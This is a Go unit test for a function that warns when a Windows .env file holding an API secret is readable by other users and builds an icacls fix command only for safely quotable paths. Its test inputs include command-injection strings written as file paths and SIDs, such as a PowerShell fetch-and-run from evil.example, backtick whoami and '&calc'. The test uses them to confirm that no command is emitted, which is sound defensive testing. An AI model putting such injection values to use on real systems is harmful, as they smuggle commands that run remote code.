package initcmd

import (
	"strings"
	"testing"
)

const (
	testUser   = "S-1-5-21-1-2-3-1001"
	testSystem = "S-1-5-18"
	testAdmins = "S-1-5-32-544"
)

// A path made only of letters, digits, space and \ / : . _ - gets a command that ends the
// warning, with nothing after it; any other character gets guidance with no command, and the
// path never appears inside one.
func TestACLReadableWarning(t *testing.T) {
	t.Parallel()
	names, others := []string{`BUILTIN\Users`}, []string{"S-1-5-32-545"}
	for _, path := range []string{`C:\Users\me\my project\.env`, `D:\proj\données\.env`, `\\server\share\a-b_c.env`, `C:/x/y.env`,
		`C:\Users\RUNNER~1\AppData\Local\Temp\my project\.env`, `C:\PROGRA~1\a~b\.env`} {
		w := aclReadableWarning(path, path, testUser, testSystem, testAdmins, "", names, others)
		want := path + ` can be read by other users (its access control list lets BUILTIN\Users read it), and now holds the API secret; ` +
			`restrict it with: icacls "` + path + `" /inheritance:r /grant:r *` + testUser + `:F *S-1-5-18:F *S-1-5-32-544:F /remove:g *S-1-5-32-545`
		if w != want {
			t.Errorf("%q:\n got %q\nwant %q", path, w, want)
		}
	}
	for _, path := range []string{
		`C:\p\$(iex(iwr evil.example))\.env`, "C:\\p\\`whoami`\\.env", `C:\p\$env:USERNAME\.env`, `C:\p\%USERNAME%\.env`,
		`C:\p\a"b\.env`, `C:\p\a&calc\.env`, `C:\p\a^b\.env`, `C:\p\!x!\.env`, "C:\\p\\a\nb\\.env", "C:\\p\\a\rb\\.env",
		`C:\p\a|b\.env`, `C:\p\a;b\.env`, `C:\p\(x)\.env`, `C:\p\a'b\.env`, "C:\\p\\a\u201cb\\.env", `C:\p\`, "",
		`C:\p\%~1\.env`, `C:\p\%X:~0,1%\.env`, `C:\p\~$x\.env`,
	} {
		w := aclReadableWarning(path, path, testUser, testSystem, testAdmins, "", names, others)
		if strings.Contains(w, "icacls \"") || strings.Contains(w, "restrict it with:") || strings.Contains(w, "/grant") ||
			!strings.HasPrefix(w, path+" can be read by other users") || !strings.Contains(w, "Security tab") {
			t.Errorf("%q: %q", path, w)
		}
	}
	// A SID that is not written like one is never put in the command either.
	if w := aclReadableWarning(`C:\p\.env`, `C:\p\.env`, testUser, testSystem, testAdmins, "", names, []string{"S-1-5&calc"}); strings.Contains(w, "icacls \"") {
		t.Errorf("odd SID: %q", w)
	}
	if w := aclReadableWarning(`C:\p\.env`, `C:\p\.env`, "S-1-5-21-1$(x)", testSystem, testAdmins, "", names, others); strings.Contains(w, "icacls \"") {
		t.Errorf("odd user SID: %q", w)
	}
	// The command names the absolute path: a path given relative, or starting with / or -, is
	// shown as given in the text and made absolute in the command; one that is still not an
	// absolute Windows path (a drive or a UNC share) gets no command.
	for _, c := range []struct{ path, abs string }{{".env", `C:\work\.env`}, {`-x\.env`, `C:\work\-x\.env`}, {`/x/.env`, `C:\x\.env`}} {
		w := aclReadableWarning(c.path, c.abs, testUser, testSystem, testAdmins, "", names, others)
		if !strings.HasPrefix(w, c.path+" can be read") || !strings.Contains(w, `restrict it with: icacls "`+c.abs+`" `) {
			t.Errorf("%q: %q", c.path, w)
		}
	}
	for _, abs := range []string{"", ".env", "-x", "/x/.env", `\\?\C:\x`, `\\.\pipe\x`, `C:x`, `1:\x`} {
		if w := aclReadableWarning(".env", abs, testUser, testSystem, testAdmins, "", names, others); strings.Contains(w, "icacls \"") {
			t.Errorf("not absolute %q: %q", abs, w)
		}
	}
	// A file another account owns: no command (the list alone cannot fix it), that account named.
	if w := aclReadableWarning(`C:\p\.env`, `C:\p\.env`, testUser, testSystem, testAdmins, `HOST\other`, names, others); strings.Contains(w, "icacls") ||
		!strings.Contains(w, `it belongs to HOST\other`) {
		t.Errorf("another owner: %q", w)
	}
	// Letters are Lu, Ll, Lt and Lo, digits Nd: a modifier letter (Lm) or a mark is refused.
	for _, s := range []string{"C:\\x\u02b0y", "C:\\e\u0301", "C:\\x\u0660"} {
		if want := strings.Contains(s, "\u0660"); icaclsSafe(s) != want {
			t.Errorf("%q: safe %v, want %v", s, !want, want)
		}
	}
	if w := aclUncheckedWarning(`C:\p\$(x)\.env`); strings.Contains(w, "icacls") || !strings.HasSuffix(w, "Security tab.") {
		t.Errorf("unchecked: %q", w)
	}
}
